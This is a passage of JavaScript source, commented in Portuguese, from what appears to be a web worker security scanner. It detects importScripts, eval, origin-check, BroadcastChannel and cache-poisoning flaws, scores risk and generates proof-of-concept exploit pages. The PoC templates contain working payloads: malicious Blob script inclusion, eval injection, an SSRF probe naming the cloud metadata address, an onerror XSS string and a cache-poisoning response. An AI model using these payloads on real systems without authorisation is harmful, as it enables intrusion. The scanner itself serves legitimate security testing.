            (node.callee.type === 'MemberExpression' && node.callee.property?.name === 'postMessage')
          ) {
            hasPostMessage = true;
          }
        },

        NewExpression(node) {
          if (node.callee.type === 'Identifier' && node.callee.name === 'Function') {
            vulnerabilities.push({
              id: 'CWE-95', title: 'Function constructor evaluation (AST Verified)',
              severity: 'HIGH', cvss: 8.1,
              description: 'Uso de new Function() detectado dentro do worker.',
              impact: 'Arbitrary execution of dynamically loaded strings',
              cwe: 'CWE-95', pattern: 'new Function(...)', exploitable: true
            });
          }
        },

        MemberExpression(node) {
          if (node.property.type === 'Identifier' && node.property.name === 'origin') {
            hasOriginCheck = true;
          }
        }
      });

      // postMessage ou listener sem verificação de origem
      if ((hasPostMessage || hasMessageListener) && !hasOriginCheck) {
        vulnerabilities.push({
          id: 'CWE-346',
          // [FIX] título mais preciso quando o problema vem do listener-side
          title: hasMessageListener
            ? 'addEventListener("message") without Origin Verification (AST Verified)'
            : 'postMessage without Origin Verification (AST Verified)',
          severity: 'MEDIUM', cvss: 5.3,
          description: 'Worker comunica via postMessage/addEventListener mas não inspeciona event.origin.',
          impact: 'Cross-origin communication hijacking or credential leakage',
          cwe: 'CWE-346', owasp: 'A01:2021 – Broken Access Control',
          pattern: hasMessageListener ? 'addEventListener("message", ...)' : 'self.postMessage(...)',
          exploitable: true
        });
      }

    } catch (err) {
      return this.analyzeWorkerWithRegex(code, filename, line);
    }

    return vulnerabilities;
  }

  // Analisador original estruturado em RegEx (Fallback)
  analyzeWorkerWithRegex(code, filename, line) {
    const vulnerabilities = [];

    if (/importScripts\s*\(\s*[\w.]+\s*\)/.test(code)) {
      const hasValidation = /if\s*\(.*?(includes|startsWith|match|===)/.test(code) || /ALLOWED|WHITELIST|TRUSTED/i.test(code);
      if (!hasValidation) {
        vulnerabilities.push({
          id: 'CWE-94', title: 'Dynamic importScripts without validation (RegEx Fallback)',
          severity: 'HIGH', cvss: 7.5,
          description: 'Worker aceita URL arbitrária em importScripts() sem validação.',
          impact: 'Arbitrary code execution, compromise of worker environment',
          cwe: 'CWE-94', owasp: 'A03:2021 – Injection',
          pattern: 'importScripts(...)', exploitable: true
        });
      }
    }

    const postMessageCount   = (code.match(/self\.postMessage/g) || []).length;
    // [FIX] incluir addEventListener('message',...) no regex também
    const listenerCount      = (code.match(/addEventListener\s*\(\s*['"]message['"]/g) || []).length;
    const originCheckCount   = (code.match(/e\.origin|event\.origin|\.origin\b/g) || []).length;

    if ((postMessageCount > 0 || listenerCount > 0) && originCheckCount === 0) {
      vulnerabilities.push({
        id: 'CWE-346',
        title: listenerCount > 0
          ? 'addEventListener("message") without origin validation (RegEx Fallback)'
          : 'postMessage without origin validation (RegEx Fallback)',
        severity: 'MEDIUM', cvss: 5.3,
        description: 'Worker usa postMessage/addEventListener sem validar message origin.',
        impact: 'Cross-origin data leakage, XSS in worker context',
        cwe: 'CWE-346', owasp: 'A01:2021 – Broken Access Control',
        pattern: listenerCount > 0 ? 'addEventListener("message",...)' : 'self.postMessage(...)',
        exploitable: true
      });
    }

    if (/eval\s*\(|new\s+Function\s*\(/.test(code)) {
      vulnerabilities.push({
        id: 'CWE-95', title: 'Use of eval or Function constructor (RegEx Fallback)',
        severity: 'HIGH', cvss: 8.1,
        description: 'Código usa eval() ou Function() que pode levar a code injection.',
        impact: 'Remote code execution',
        cwe: 'CWE-95', pattern: 'eval/Function', exploitable: true
      });
    }

    return vulnerabilities;
  }

  // ============================================================================
  // PHASE 3: VULNERABILITY ANALYSIS
  // ============================================================================
  async phase3_analysis() {
    log('═'.repeat(80), 'cyan');
    log('PHASE 3: VULNERABILITY ANALYSIS', 'bright', `${icons.shield} `);
    log('═'.repeat(80), 'cyan');
    console.log('');

    if (this.results.blob_workers.length > 0) {
      for (const blobWorker of this.results.blob_workers) {
        blobWorker.vulnerabilities?.forEach(vuln => {
          log(`[${vuln.severity}] ${vuln.title}`, vuln.severity === 'HIGH' ? 'red' : 'yellow', `  ${icons.vuln} `);
          this.results.vulnerabilities.active.push({
            ...vuln, source_file: `blob-worker (${blobWorker.size} bytes)`, line: 0, status: 'ACTIVE'
          });
        });
      }
    }

    if (this.results.extracted_code.length > 0) {
      for (const extracted of this.results.extracted_code) {
        extracted.vulnerabilities.forEach(vuln => {
          log(`[${vuln.severity}] ${vuln.title}`, vuln.severity === 'HIGH' ? 'red' : 'yellow', `  ${icons.vuln} `);
          this.results.vulnerabilities.active.push({
            ...vuln, source_file: extracted.source_bundle, line: extracted.line, status: 'ACTIVE'
          });
        });
      }
    }

    // [NEW] canais de mensagem sem validação de origem = finding latente
    if (this.results.message_channels.length > 0) {
      const mcFinding = {
        id: 'CWE-346',
        title: 'MessageChannel detected – origin not enforceable',
        severity: 'LOW', cvss: 3.1,
        description: `${this.results.message_channels.length} instância(s) de MessageChannel criadas em runtime. MessageChannel não impõe SOP; verifique se ports são expostos a contextos não confiáveis.`,
        impact: 'Potential cross-context data leakage if port1/port2 are shared unsafely',
        cwe: 'CWE-346', status: 'LATENT'
      };
      this.results.vulnerabilities.latent.push(mcFinding);
      log(`[LOW] ${mcFinding.title}`, 'yellow', `  ${icons.warning} `);
    }

    if (this.results.broadcast_channels.length > 0) {
      for (const bc of this.results.broadcast_channels) {
        const bcFinding = {
          id: 'CWE-346',
          title: `BroadcastChannel "${bc.name}" detected – no origin isolation`,
          severity: 'MEDIUM', cvss: 4.8,
          description: `BroadcastChannel com nome "${bc.name}" detectado. Qualquer frame da mesma origem pode escutar; verifique se dados sensíveis são transmitidos.`,
          impact: 'Sensitive data broadcast readable by any same-origin context',
          cwe: 'CWE-346', status: 'LATENT'
        };
        this.results.vulnerabilities.latent.push(bcFinding);
        log(`[MEDIUM] ${bcFinding.title}`, 'yellow', `  ${icons.vuln} `);
      }
    }

    // ── BroadcastChannel fuzzing findings → vulnerabilities ──────────────────
    // Eleva BC findings de fuzzing ativo para o pipeline unificado de vulns.
    // Deduplicamos por canal+tipo para não criar uma entrada por payload.
    const bcActive    = this.results.broadcast_channel_findings.filter(f => f.status === 'ACTIVE');
    const bcAccessSet = new Set();
    const bcEchoSet   = new Set();

    for (const bcf of bcActive) {
      if (bcf.finding === 'BC-ACCESSIBLE' && !bcAccessSet.has(bcf.channel_name)) {
        bcAccessSet.add(bcf.channel_name);
        this.results.vulnerabilities.active.push({
          ...bcf,
          source_file: '(runtime)',
          line: 0,
          analysis_type: 'BC-FUZZ',
        });
        log(`[MEDIUM] BC acessível confirmado: "${bcf.channel_name}"`, 'yellow', `  ${icons.vuln} `);
      }

      if (bcf.finding === 'BC-ECHO-SIG' && !bcEchoSet.has(bcf.channel_name)) {
        bcEchoSet.add(bcf.channel_name);

        // Verifica se há DOM XSS confirmado na mesma sessão — se sim, promove para CRITICAL
        const confirmedXss = this.results.dom_xss_findings.filter(f => f.sig_confirmed);
        if (confirmedXss.length > 0) {
          const escalated = {
            ...bcf,
            severity:      'CRITICAL',
            cvss:          9.0,
            title:         `[CONFIRMED] BroadcastChannel "${bcf.channel_name}" echo → DOM XSS`,
            description:   `Canal "${bcf.channel_name}" ecoou a assinatura do fuzzer E um sink de DOM ` +
                           `foi ativado com a mesma assinatura na mesma sessão. Vetor confirmado: ` +
                           `attacker→BC→listener→DOM sink.`,
            status:        'BC-ECHO-DOM-XSS-CONFIRMED',
            xss_finding:   confirmedXss[0],
            source_file:   '(runtime)',
            line:          0,
            analysis_type: 'BC-FUZZ+CORRELATION',
          };
          this.results.vulnerabilities.critical.push(escalated);
          log(`[CRITICAL] BC echo escalado para DOM XSS — canal: "${bcf.channel_name}"`, 'red', `  ${icons.bomb} `);
        } else {
          this.results.vulnerabilities.active.push({
            ...bcf,
            source_file:   '(runtime)',
            line:          0,
            analysis_type: 'BC-FUZZ',
          });
          log(`[HIGH] BC eco confirmado: "${bcf.channel_name}" — assinatura retornou`, 'red', `  ${icons.vuln} `);
        }
      }
    }

    this.calculateSecurityScore();

    // Sumário de secret findings
    if (this.results.secret_findings.length > 0) {
      console.log('');
      log('─'.repeat(80), 'yellow');
      log(`SECRET SCANNER SUMMARY: ${this.results.secret_findings.length} credential(s) detectada(s)`, 'bright', `🔑 `);
      log('─'.repeat(80), 'yellow');
      for (const sf of this.results.secret_findings) {
        const sev = sf.severity === 'CRITICAL' ? 'red' : sf.severity === 'HIGH' ? 'red' : 'yellow';
        log(`[${sf.severity}] ${sf.name} (${sf.service})`, sev, `  ${icons.star} `);
        log(`Value  : ${sf.redacted_value}`, 'dim', `    ${icons.arrow} `);
        log(`Source : ${sf.source_file}:${sf.line}${sf.in_comment ? ' [in comment]' : ''}`, 'dim', `    ${icons.arrow} `);
        if (sf.code_snippet) {
          log(`Context: ${sf.code_snippet.substring(0, 100)}`, 'dim', `    ${icons.code} `);
        }
        console.log('');
      }
    }

    // Sumário de taint findings
    if (this.results.taint_findings.length > 0) {
      console.log('');
      log('─'.repeat(80), 'magenta');
      log(`TAINT ANALYSIS SUMMARY: ${this.results.taint_findings.length} fluxo(s) confirmado(s)`, 'bright', `${icons.dna} `);
      log('─'.repeat(80), 'magenta');
      for (const tf of this.results.taint_findings) {
        const sev = tf.severity === 'CRITICAL' ? 'red' : tf.severity === 'HIGH' ? 'red' : 'yellow';
        log(`[${tf.severity}] ${tf.title}`, sev, `  ${icons.bomb} `);
        log(`Source : ${tf.source}`, 'dim', `    ${icons.arrow} `);
        log(`Chain  : ${tf.taint_chain.join(' → ')}`, 'dim', `    ${icons.arrow} `);
        log(`Sink @ : ${tf.sink_file}:${tf.sink_line}`, 'dim', `    ${icons.arrow} `);
        if (tf.code_snippet) {
          log(`Snippet: ${tf.code_snippet.substring(0, 120)}`, 'dim', `    ${icons.code} `);
        }
        console.log('');
      }
    }
  // ── Cache Poisoning Correlation ────────────────────────────────────────
    // Cruza findings CWE-525 (cache write suspeito) com DOM XSS confirmado
    // capturado na mesma sessão. Se ambos existem, promove para CRITICAL.
    const cacheFindings = this.results.vulnerabilities.active
      .filter(f => f.id === 'CWE-525');

    const confirmedXssFindings = this.results.dom_xss_findings
      .filter(f => f.sig_confirmed === true);

    if (cacheFindings.length > 0 && confirmedXssFindings.length > 0) {
      // Bug 6 Fix: usa Set para rastrear findings já removidos de vulnerabilities.active.
      //
      // Problema anterior: o loop iterava sobre cacheFindings (snapshot imutável) mas
      // fazia splice no array original vulnerabilities.active. Com dois ou mais cache
      // findings, o segundo indexOf poderia retornar -1 (o array já havia mudado de
      // tamanho e posição pelo primeiro splice), fazendo o segundo finding ser promovido
      // para critical SEM ser removido de active — duplicata silenciosa no report.
      //
      // Fix: removedCacheSet registra cada referência de objeto já removida.
      // Antes de qualquer splice, verifica se o finding ainda não foi processado.
      // Garante exatamente uma remoção por finding, independente do tamanho da lista.
      const removedCacheSet = new Set();

      for (const cacheFinding of cacheFindings) {
        const correlatedXss = confirmedXssFindings[0]; // associa ao primeiro XSS confirmado da sessão

        const promotedFinding = {
          id:            'CWE-525',
          title:         '[CONFIRMED] Cache Poisoning escalated to DOM XSS',
          severity:      'CRITICAL',
          cvss:          9.0,
          cwe:           'CWE-525',
          owasp:         'A04:2021 – Insecure Design',
          status:        'CACHE-POISON-CONFIRMED',
          order:         'second-order',
          exploitable:   true,
          analysis_type: 'RUNTIME+CORRELATION',
          description:   'Cache write suspeito confirmado na mesma sessão que DOM XSS com assinatura do fuzzer. ' +
                         'O dado controlável pelo atacante foi escrito no cache via caches.put() e posteriormente ' +
                         'chegou a um sink de DOM, confirmando o vetor de cache poisoning → DOM XSS.',
          impact:        'Cache poisoning com escalada confirmada para DOM XSS. Atacante pode envenenar o cache ' +
                         'do Service Worker com payload arbitrário que será executado em requisições futuras de ' +
                         'qualquer visitante da origem.',
          cache_finding: cacheFinding,
          xss_finding:   correlatedXss,
        };

        // Bug 6 Fix: só remove se ainda não foi processado (guard contra splice em índice errado)
        if (!removedCacheSet.has(cacheFinding)) {
          const idx = this.results.vulnerabilities.active.indexOf(cacheFinding);
          if (idx !== -1) {
            this.results.vulnerabilities.active.splice(idx, 1);
            removedCacheSet.add(cacheFinding);
          }
        }

        this.results.vulnerabilities.critical.push(promotedFinding);
        log(`Cache Poisoning escalado para DOM XSS confirmado — sink: ${correlatedXss.sink}`, 'red', `${icons.vuln} `);
      }

      // Penalidade adicional: o vetor cache poisoning merece score próprio
      // (-15 e não -40 completo pois o DOM XSS já foi penalizado em calculateSecurityScore)
      this.results.security_score = Math.max(0, this.results.security_score - 15);

    } else if (cacheFindings.length > 0) {
      // Cache writes suspeitos detectados, mas escalada para DOM não confirmada nessa sessão
      log(`${cacheFindings.length} cache write(s) suspeito(s) detectado(s) — escalada para DOM XSS não confirmada nessa sessão`, 'yellow', `${icons.worker} `);
    }
  }

  calculateSecurityScore() {
    let score = 100;
    // Bug 8 Fix: exclui taint findings de activeHigh/activeMedium para evitar double-counting.
    // analyzeWorkerCode() empurra taint findings não-CRITICAL para vulnerabilities.active
    // E também para taint_findings. Sem este filtro, um finding HIGH seria penalizado
    // por taintHigh (-25) E por activeHigh (-20) = -45 em vez de -25.
    const activeHigh    = this.results.vulnerabilities.active
      .filter(v => v.severity === 'HIGH'   && v.analysis_type !== 'TAINT').length;
    const activeMedium  = this.results.vulnerabilities.active
      .filter(v => v.severity === 'MEDIUM' && v.analysis_type !== 'TAINT').length;
    const latentHigh    = this.results.workers.latent.filter(v => v.severity === 'HIGH').length;
    const latentMedium  = this.results.vulnerabilities.latent.filter(v => v.severity === 'MEDIUM').length;
    const taintCritical  = this.results.vulnerabilities.critical.length;
    const taintHigh      = this.results.taint_findings.filter(t => t.severity === 'HIGH').length;
    const taintMedium    = this.results.taint_findings.filter(t => t.severity === 'MEDIUM').length;
    const secretCritical = this.results.secret_findings.filter(s => s.severity === 'CRITICAL').length;
    const secretHigh     = this.results.secret_findings.filter(s => s.severity === 'HIGH').length;
    const secretMedium   = this.results.secret_findings.filter(s => s.severity === 'MEDIUM').length;
    // [FIX Bug #2] dom_xss_hits nao existe em this.results — campo correto e dom_xss_findings.
    // Filtra apenas sig_confirmed===true para nao penalizar sinks apenas observados.
    const domXssHits     = this.results.dom_xss_findings.filter(f => f.sig_confirmed === true).length;
    // BC echo confirmado com assinatura do fuzzer — dado controlável transitou pelo canal
    const bcEchoConfirmed = this.results.broadcast_channel_findings.filter(f => f.sig_confirmed === true).length;

    // CSP: ausência ou má configuração — penalidade baseada nos findings gerados por analyzeCsp
    // Exclui do contador activeHigh/activeMedium para evitar double-counting
    const cspHighFindings  = (this.results.csp_analysis?.findings || [])
      .filter(f => f.severity === 'HIGH').length;
    const cspMediumFindings = (this.results.csp_analysis?.findings || [])
      .filter(f => f.severity === 'MEDIUM').length;

    // CORS: findings por script de worker — separados do pipeline activeHigh/activeMedium
    const corsHighFindings   = this.results.cors_findings.filter(f => f.severity === 'HIGH').length;
    const corsMediumFindings = this.results.cors_findings.filter(f => f.severity === 'MEDIUM').length;

    // 1. Calcula deduções de vulnerabilidades ativas/exploráveis (severas)
    score -= (taintCritical  * 40);
    score -= (taintHigh      * 25);
    score -= (taintMedium    * 10);
    score -= (secretCritical * 35);
    score -= (secretHigh     * 20);
    score -= (secretMedium   * 10);
    score -= (domXssHits     * 25);
    score -= (bcEchoConfirmed * 20);  // BC echo confirmado: vetor ativo, pode escalar para DOM XSS
    score -= (activeHigh     * 20);
    score -= (activeMedium   * 10);
    // CSP/CORS: penalidades moderadas — são defesas em profundidade, não vulns primárias.
    // CSP ausente ou permissivo amplifica o impacto de outros achados.
    // CORS wildcard em scripts de worker permite carregamento cross-origin.
    score -= (cspHighFindings   * 15);
    score -= (cspMediumFindings *  8);
    score -= (corsHighFindings  * 12);
    score -= (corsMediumFindings * 6);

    // 2. Calcula deduções de achados latentes (potenciais/estruturais)
    let latentDeduction = 0;
    latentDeduction += (latentHigh   * 10);
    latentDeduction += (latentMedium *  5);

    // Regra de Mitigação: Limita a dedução de achados puramente latentes a no máximo 20 pontos.
    // Isso garante que uma aplicação sem falhas ativas nunca caia abaixo de 80 (risco LOW).
    score -= Math.min(20, latentDeduction);

    this.results.security_score = Math.max(0, score);
    this.results.risk_level = this.results.security_score >= 80 ? 'LOW'
                            : this.results.security_score >= 50 ? 'MEDIUM'
                            : 'HIGH';
  }

  // ============================================================================
  // POC GENERATOR
  // Gera um arquivo HTML auto-contido por finding exploitável.
  // Cada PoC pode ser aberto diretamente no browser — sem servidor necessário.
  // ============================================================================

  generateAllPocs() {
    if (!this.options.generatePoc) return;

    const pocDir = join(this.options.outputDir, 'poc');
    mkdirSync(pocDir, { recursive: true });

    // Fontes de findings exploitáveis:
    // 1. Taint findings (CRITICAL/HIGH com exploitable: true)
    // 2. Active vulns com exploitable: true
    const candidates = [
      ...this.results.taint_findings.filter(f => f.exploitable),
      ...this.results.vulnerabilities.active.filter(f => f.exploitable && !f.analysis_type),
      ...this.results.vulnerabilities.critical.filter(f => f.exploitable && !f.analysis_type),
    ];

    if (candidates.length === 0) {
      log('Nenhum finding exploitável para gerar PoC.', 'dim', `${icons.info} `);
      return;
    }

    log(`Gerando ${candidates.length} PoC(s)...`, 'cyan', `${icons.fire} `);

    candidates.forEach((finding, idx) => {
      const pocId    = String(idx + 1).padStart(3, '0');
      const cweSlug  = (finding.id || 'UNKNOWN').replace(/[^a-zA-Z0-9]/g, '-');
      const sinkSlug = this._sinkSlug(finding);
      const filename = `poc-${pocId}-${cweSlug}-${sinkSlug}.html`;
      const pocPath  = join(pocDir, filename);

      const html = this._buildPocHtml(finding, pocId);
      writeFileSync(pocPath, html);

      this.results.poc_files.push({
        poc_id:   pocId,
        filename,
        path:     pocPath,
        cwe:      finding.id,
        severity: finding.severity,
        title:    finding.title,
      });

      log(`  [${finding.severity}] ${filename}`, finding.severity === 'CRITICAL' ? 'red' : 'yellow', `  ${icons.bomb} `);
    });
  }

  _sinkSlug(finding) {
    // Deriva um slug legível a partir do título ou CWE
    const title = (finding.title || '').toLowerCase();
    if (title.includes('importscripts')) return 'importScripts-RCE';
    if (title.includes('eval'))          return 'eval-injection';
    if (title.includes('new function'))  return 'Function-injection';
    if (title.includes('fetch'))         return 'fetch-SSRF';
    if (title.includes('xmlhttp'))       return 'XHR-SSRF';
    if (title.includes('postmessage') && title.includes('exfil')) return 'postMessage-exfil';
    if (title.includes('postmessage'))   return 'postMessage-noOrigin';
    if (title.includes('storage'))       return 'storage-taint';
    if ((finding.id || '').includes('755')) return 'worker-crash';
    return 'generic';
  }

  // Decide qual payload usar baseado na source do taint
  _resolvePayloadDelivery(finding) {
    const source = (finding.source || '').toLowerCase();
    const chain  = (finding.taint_chain || []).join(' ').toLowerCase();

    // Extrai o nome do campo de e.data se possível: "e.data.scriptUrl" → "scriptUrl"
    const dataFieldMatch = (finding.source || '').match(/\w+\.data \[.*\]/);
    let dataField = null;
    if (dataFieldMatch) {
      // Tenta extrair da chain o primeiro .campo após data
      const chainStr = (finding.taint_chain || []).join(' → ');
      const fieldMatch = chainStr.match(/\.(\w+)/);
      if (fieldMatch) dataField = fieldMatch[1];
    }

    if (source.includes('self.name')) {
      return { via: 'workerName', field: null };
    }
    if (source.includes('location.')) {
      const locField = source.match(/location\.(\w+)/)?.[1] || 'search';
      return { via: 'locationParam', field: locField };
    }
    // Default: e.data ou e.data.field
    return { via: 'postMessage', field: dataField };
  }

  _buildPocHtml(finding, pocId) {
    const target    = this.results.scan_metadata.target;
    const workerUrl = this.results.workers.active[0]?.url
                   || this.results.blob_workers[0]?.url
                   || '__WORKER_URL__';

    const delivery  = this._resolvePayloadDelivery(finding);
    const cwe       = finding.id || 'UNKNOWN';
    const title     = finding.title || 'Security Finding';
    const chain     = (finding.taint_chain || []).join(' → ');
    const sinkFile  = finding.sink_file || finding.source_file || '(unknown)';
    const sinkLine  = finding.sink_line  || finding.line || 0;
    const snippet   = (finding.code_snippet || '').replace(/</g, '&lt;').replace(/>/g, '&gt;');
    const sevColor  = { CRITICAL: '#dc2626', HIGH: '#f97316', MEDIUM: '#eab308' }[finding.severity] || '#64748b';

    // ── Bug 7 Fix: escHtml — escapa entidades HTML antes de interpolar em atributos ─────
    // Problema: workerUrl e target eram interpolados crus no template literal Node.js.
    // URLs reais contêm & (quebra entidade HTML), " (fecha atributo value="..."),
    // < > (interpretados como tags), ' (fecha atributos com aspas simples).
    // escHtml() converte os cinco caracteres especiais para entidades seguras.
    // Não aplicamos em snippet/chain que já fazem .replace(/</g,'&lt;') próprio
    // para evitar double-encoding.
    const escHtml = (s) => String(s)
      .replace(/&/g,  '&amp;')
      .replace(/"/g,  '&quot;')
      .replace(/'/g,  '&#39;')
      .replace(/</g,  '&lt;')
      .replace(/>/g,  '&gt;');

    const escWorkerUrl = escHtml(workerUrl);
    const escTarget    = escHtml(target);

    // ── Template de payloads por sink ────────────────────────────────────────
    const PAYLOAD_TEMPLATES = {
      'CWE-94-importScripts': {
        label:        'Remote Script Inclusion via importScripts',
        // O payload é uma URL de Blob com código malicioso que reporta de volta
        buildScript: (delivery) => {
          const msgPayload = delivery.field
            ? `{ ${delivery.field}: blobUrl }`
            : `blobUrl`;
          return `
// 1. Cria um script malicioso embutido como Blob (simula o script do atacante)
const maliciousCode = \`
  self.postMessage({
    pwned: true,
    proof: 'importScripts executado com URL controlada pelo atacante',
    workerOrigin: self.location.href,
    timestamp: new Date().toISOString()
  });
\`;
const blob    = new Blob([maliciousCode], { type: 'application/javascript' });
const blobUrl = URL.createObjectURL(blob);

// 2. Instancia o worker alvo
log('Instanciando worker: ' + WORKER_URL);
const worker = new Worker(WORKER_URL);

// 3. Aguarda inicialização e envia payload
worker.onmessage = (e) => {
  if (e.data?.pwned) {
    showResult('EXPLOITED', e.data, true);
  } else {
    log('Worker respondeu: ' + JSON.stringify(e.data));
  }
};
worker.onerror = (err) => log('Erro no worker: ' + err.message, true);

setTimeout(() => {
  log('Enviando payload: importScripts com URL do atacante...');
  worker.postMessage(${msgPayload});
}, 500);`;
        }
      },

      'CWE-95-eval': {
        label: 'Code Injection via eval() / new Function()',
        buildScript: (delivery) => {
          const code    = `self.postMessage({ pwned: true, proof: 'eval executado', origin: self.location.href })`;
          const msgPayload = delivery.field
            ? `{ ${delivery.field}: \`${code}\` }`
            : `\`${code}\``;
          return `
const worker = new Worker(WORKER_URL);

worker.onmessage = (e) => {
  if (e.data?.pwned) {
    showResult('EXPLOITED', e.data, true);
  } else {
    log('Resposta do worker: ' + JSON.stringify(e.data));
  }
};
worker.onerror = (err) => log('Erro: ' + err.message, true);

setTimeout(() => {
  log('Enviando payload de code injection...');
  worker.postMessage(${msgPayload});
}, 500);`;
        }
      },

      'CWE-918-fetch': {
        label: 'SSRF via fetch() com URL controlada',
        buildScript: (delivery) => {
          const msgPayload = delivery.field
            ? `{ ${delivery.field}: receptorUrl }`
            : `receptorUrl`;
          return `
// Cria um endpoint receptor como Blob para capturar a requisição do worker
// (demonstra que o worker faz fetch para URL controlada pelo atacante)
const receptorScript = \`
  self.onmessage = async (e) => {
    // Simulação: em ambiente real o alvo seria http://169.254.169.254/
    const target = e.data?.url || e.data;
    try {
      const res = await fetch(target);
      self.postMessage({ pwned: true, status: res.status, url: target, proof: 'fetch SSRF confirmado' });
    } catch(err) {
      self.postMessage({ pwned: true, error: err.message, url: target, proof: 'fetch SSRF — request disparado (CORS bloqueou resposta, mas request chegou ao destino)' });
    }
  };
\`;

// Endpoint que receberá a requisição SSRF
const receptorBlob = new Blob([\`self.onmessage=()=>{}\`], { type: 'application/javascript' });
const receptorUrl  = URL.createObjectURL(receptorBlob);

log('Receptor criado em: ' + receptorUrl);
log('Instanciando worker alvo...');

const worker = new Worker(WORKER_URL);
worker.onmessage = (e) => {
  if (e.data?.pwned) showResult('EXPLOITED', e.data, true);
  else log('Resposta: ' + JSON.stringify(e.data));
};
worker.onerror = (e) => log('Worker error: ' + e.message, true);

setTimeout(() => {
  log('Enviando URL controlada para fetch() do worker...');
  worker.postMessage(${msgPayload});
}, 500);`;
        }
      },

      'CWE-201-postMessage': {
        label: 'Data Exfiltration via postMessage sem validação de origin',
        buildScript: (delivery) => {
          const msgPayload = delivery.field
            ? `{ ${delivery.field}: sensitivePayload }`
            : `sensitivePayload`;
          return `
// Registra listener para capturar dados exfiltrados
window.addEventListener('message', (e) => {
  log('Mensagem recebida de worker (origin: ' + e.origin + '): ' + JSON.stringify(e.data));
  if (e.data && typeof e.data === 'object') {
    showResult('EXFILTRATION CAPTURED', e.data, true);
  }
});

const sensitivePayload = { secret: 'attacker-controlled-data', token: 'exfil-test-12345' };
const worker = new Worker(WORKER_URL);
worker.onerror = (e) => log('Erro: ' + e.message, true);

setTimeout(() => {
  log('Enviando dado controlado para testar eco via postMessage...');
  worker.postMessage(${msgPayload});
}, 500);`;
        }
      },

      'CWE-346-noOrigin': {
        label: 'Cross-Origin Message Accepted (sem verificação de origin)',
        buildScript: (_delivery) => `
// Testa se o worker/listener aceita mensagens sem verificar event.origin
const iframe = document.createElement('iframe');
iframe.style.display = 'none';
iframe.src = 'about:blank';
document.body.appendChild(iframe);

window.addEventListener('message', (e) => {
  log('Resposta recebida (origin: "' + e.origin + '"): ' + JSON.stringify(e.data));
  showResult('ORIGIN NOT VALIDATED', { received_from: e.origin, data: e.data }, true);
});

const worker = new Worker(WORKER_URL);
worker.onmessage = (e) => {
  log('Worker respondeu sem checar origin: ' + JSON.stringify(e.data));
  showResult('NO ORIGIN CHECK', e.data, true);
};
worker.onerror = (e) => log('Erro: ' + e.message, true);

setTimeout(() => {
  log('Enviando mensagem sem origin válido...');
  worker.postMessage({ type: 'test', src: 'attacker-origin', payload: 'xss-probe' });
}, 500);`
      },

      'CWE-755-crash': {
        label: 'Worker DoS via unhandled exception',
        buildScript: (_delivery) => `
const crashPayloads = [null, undefined, [], {}, '{"broken":',
  { __proto__: { x: 1 } }, 'A'.repeat(100000)];
let idx = 0;

const worker = new Worker(WORKER_URL);
worker.onerror = (err) => {
  showResult('WORKER CRASHED', {
    payload: String(crashPayloads[idx]),
    error: err.message,
    filename: err.filename,
    lineno: err.lineno
  }, true);
};
worker.onmessage = (e) => log('Resposta: ' + JSON.stringify(e.data));

const sendNext = () => {
  if (idx >= crashPayloads.length) { log('Todos os payloads enviados.'); return; }
  log('Enviando payload #' + idx + ': ' + JSON.stringify(crashPayloads[idx]));
  try { worker.postMessage(crashPayloads[idx]); } catch(e) { log('Erro ao enviar: ' + e.message); }
  idx++;
  setTimeout(sendNext, 800);
};
sendNext();`
      },

      'CWE-922-storage': {
        label: 'Tainted data stored in browser storage',
        buildScript: (delivery) => {
          const msgPayload = delivery.field
            ? `{ ${delivery.field}: '<img src=x onerror=\\"this.dataset.pwned=1\\"/>' }`
            : `'<img src=x onerror=\\"this.dataset.pwned=1\\"/>'`;
          return `
// Envia dado malicioso que será persistido no storage pelo worker
const worker = new Worker(WORKER_URL);
worker.onmessage = (e) => log('Resposta: ' + JSON.stringify(e.data));
worker.onerror   = (e) => log('Erro: ' + e.message, true);

setTimeout(() => {
  log('Enviando dado contaminado para armazenamento...');
  worker.postMessage(${msgPayload});

  // Verifica storage após delay
  setTimeout(() => {
    const lsKeys   = Object.keys(localStorage);
    const ssKeys   = Object.keys(sessionStorage);
    log('localStorage keys: ' + JSON.stringify(lsKeys));
    log('sessionStorage keys: ' + JSON.stringify(ssKeys));
    showResult('STORAGE TAINTED', { localStorage: lsKeys, sessionStorage: ssKeys }, lsKeys.length > 0 || ssKeys.length > 0);
  }, 1500);
}, 500);`;
        }
      },
      'CWE-525-cachePoisoning': {
        label: 'Client-Side Cache Poisoning via caches.put() com Request/Response contaminada',
        buildScript: (delivery) => {
          const msgPayload = delivery.field
            ? `{ ${delivery.field}: poisonedUrl }`
            : `poisonedUrl`;
          return `
// 1. Cria uma Response maliciosa que será armazenada no cache pelo worker
const maliciousBody = '<img src=x onerror="document.title=\\'CACHE_POISONED\\';console.warn(\\'[BW_CACHE_POC] XSS via cache poisoning confirmado\\')">';
const poisonedResponse = new Response(maliciousBody, {
  headers: { 'Content-Type': 'text/html', 'X-Poisoned-By': 'BadWorker-PoC' }
});

// 2. URL alvo do envenenamento (rota que a aplicação confia)
const poisonedUrl = WORKER_URL.replace(/\\/[^\\/]*$/, '/') + 'poisoned-route';

log('URL a envenenar no cache: ' + poisonedUrl);
log('Instanciando worker alvo...');
const worker = new Worker(WORKER_URL);

worker.onmessage = async (e) => {
  log('Resposta do worker: ' + JSON.stringify(e.data));

  // 3. Verifica se o cache foi envenenado
  try {
    const cacheNames = await window.caches.keys();
    log('Caches disponíveis: ' + JSON.stringify(cacheNames));
    for (const name of cacheNames) {
      const cache    = await window.caches.open(name);
      const matched  = await cache.match(poisonedUrl);
      if (matched) {
        const body = await matched.text();
        showResult('CACHE POISONED', {
          cacheName: name,
          poisonedUrl,
          bodyPreview: body.slice(0, 300),
          proof: 'caches.match() retornou Response controlada pelo atacante'
        }, true);
        return;
      }
    }
    log('Cache ainda não envenenado — verifique se o worker processa a mensagem corretamente.');
  } catch (err) {
    log('Erro ao verificar cache: ' + err.message, true);
  }
};
worker.onerror = (e) => log('Erro no worker: ' + e.message, true);

setTimeout(() => {
  log('Enviando payload de cache poisoning...');
  worker.postMessage(${msgPayload});
}, 500);`;
        }
      },
    };
    // Seleciona template
    const templateKey = this._selectTemplate(finding);
    const template    = PAYLOAD_TEMPLATES[templateKey] || PAYLOAD_TEMPLATES['CWE-346-noOrigin'];
    const scriptBody  = template.buildScript(delivery);

    return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width, initial-scale=1.0">
<title>PoC #${pocId} — ${cwe} — BadWorker v3.9.10</title>
<style>
  *{box-sizing:border-box;margin:0;padding:0}
